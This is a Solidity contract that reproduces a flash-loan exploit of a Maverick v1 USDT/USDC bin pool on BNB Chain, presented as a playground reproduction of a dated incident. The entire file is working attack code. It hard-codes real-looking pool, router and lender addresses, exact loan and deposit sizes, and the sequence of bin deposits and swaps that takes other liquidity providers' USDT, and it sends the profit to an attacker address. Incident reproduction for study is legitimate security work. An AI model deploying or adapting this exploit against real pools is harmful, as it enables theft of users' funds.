// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-04 MaverickBinPool02 incident (BNB Chain, attack tx 1).
// Same calls as the Foundry suite, with no cheats: a Lista Moolah flash loan supplies the USDT
// working capital, so the contract starts empty and the USDT left after the loan is pulled back is
// the profit.
//
// The Maverick v1 bin pool's swap pays out of every bin at the active tick but debits only the
// kind-0 bin. The attacker opens four bins at one tick: kind 0 holds X USDT + 1 wei USDC, kinds 1-3
// are sized 1000 wei of USDT smaller so they take 0 USDC. A USDC-in swap for 2X USDT then pays out
// 2X but only debits kind 0, so the three 0-USDC bins keep their full USDT. Withdrawing the four
// bins returns 3X USDT plus the USDC paid, i.e. X USDT more than was deposited. X is the other LPs'
// USDT, which their bins still record but the pool no longer holds.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMaverickPool {
    struct AddLiquidityParams {
        uint8 kind;
        int32 pos;
        bool isDelta;
        uint128 deltaA;
        uint128 deltaB;
    }

    struct RemoveLiquidityParams {
        uint128 binId;
        uint128 amount;
    }

    function addLiquidity(uint256 tokenId, AddLiquidityParams[] calldata params, bytes calldata data)
        external
        returns (uint256, uint256, bytes memory);
    function removeLiquidity(address recipient, uint256 tokenId, RemoveLiquidityParams[] calldata params)
        external
        returns (uint256, uint256, bytes memory);
    function swap(address recipient, uint256 amount, bool tokenAIn, bool exactOutput, uint256 sqrtPriceLimit, bytes calldata data)
        external
        returns (uint256, uint256);
    function binPositions(int32 tick, uint256 kind) external view returns (uint128);
}

interface IPosition {
    function mint(address to) external returns (uint256);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955); // tokenA
    IERC20 constant USDC = IERC20(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d); // tokenB
    IPosition constant POSITION = IPosition(0x23Aeaf001E5DF9d7410EE6C6916f502b7aC8e9D0);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMaverickPool constant POOL = IMaverickPool(0xf7cfCA5380452540eE6CBbbA4FB6267073Ae2F0a); // USDT/USDC pool

    int32 constant TICK = 18; // the attacker's tick, above every other LP's bin
    uint256 constant LOAN = 2_199_436_865_033_311_828_904; // USDT flash loan from Moolah
    uint256 constant A_TO_B = 824_788_824_387_491_935_839; // USDT swapped to USDC on PancakeSwap
    uint128 constant POOL_B = 7_293_128_333_289_819_938; // the pool's USDC, bought in the ordinary swap
    uint128 constant X = 274_929_608_129_163_978_613; // the pool's USDT, deposited in each of the four bins

    bool payA; // which token the running pool swap pays in

    function run() external payable {
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(MOOLAH), type(uint256).max); // Moolah pulls the loan back after the callback
        USDC.approve(address(ROUTER), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), LOAN, "");
        uint256 profit = USDT.balanceOf(address(this));
        USDT.transfer(ATTACKER, profit);
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "sender");

        // 0. Buy USDC on PancakeSwap.
        sell(USDT, USDC, A_TO_B);
        uint256 tokenId = POSITION.mint(address(this));

        // 1. Ordinary swap: a USDC-only bin above every LP bin, buy the pool's USDC with USDT, remove the bin.
        // The active tick is now the attacker's and every other LP bin holds USDT only.
        add(tokenId, 0, 0, POOL_B);
        payA = true;
        POOL.swap(address(this), POOL_B, true, true, 0, "");
        remove(tokenId, 1);

        // 2. Four bins at that tick. Kind 0 takes X = the LPs' USDT and 1 wei of USDC. Kinds 1-3 are 1000 wei
        // smaller, which leaves them with no USDC.
        add(tokenId, 0, X, 1);
        for (uint8 k = 1; k < 4; k++) add(tokenId, k, X - 1000, 100);

        // 3. Buy 2X of USDT with USDC: the swap pays out of all four bins but debits only the kind-0 bin.
        payA = false;
        POOL.swap(address(this), 2 * uint256(X), false, true, 0, "");

        // 4. Withdraw the four bins (returns 3X USDT) and sell all the USDC back to USDT on PancakeSwap.
        remove(tokenId, 4);
        sell(USDC, USDT, USDC.balanceOf(address(this)));
    }

    function sell(IERC20 tokenIn, IERC20 tokenOut, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(tokenIn), address(tokenOut));
        ROUTER.swapExactTokensForTokens(amount, 1, path, address(this), block.timestamp);
    }

    function add(uint256 tokenId, uint8 kind, uint128 a, uint128 b) internal {
        IMaverickPool.AddLiquidityParams[] memory p = new IMaverickPool.AddLiquidityParams[](1);
        p[0] = IMaverickPool.AddLiquidityParams(kind, TICK, false, a, b);
        POOL.addLiquidity(tokenId, p, "");
    }

    function remove(uint256 tokenId, uint8 kinds) internal {
        IMaverickPool.RemoveLiquidityParams[] memory p = new IMaverickPool.RemoveLiquidityParams[](kinds);
        for (uint8 k = 0; k < kinds; k++) {
            p[k] = IMaverickPool.RemoveLiquidityParams(POOL.binPositions(TICK, k), type(uint128).max);
        }
        POOL.removeLiquidity(address(this), tokenId, p);
    }

    function addLiquidityCallback(uint256 amountA, uint256 amountB, bytes calldata) external {
        require(msg.sender == address(POOL), "add cb");
        if (amountA > 0) USDT.transfer(msg.sender, amountA);
        if (amountB > 0) USDC.transfer(msg.sender, amountB);
    }

    function swapCallback(uint256 amountToPay, uint256, bytes calldata) external {
        require(msg.sender == address(POOL), "swap cb");
        (payA ? USDT : USDC).transfer(msg.sender, amountToPay);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}
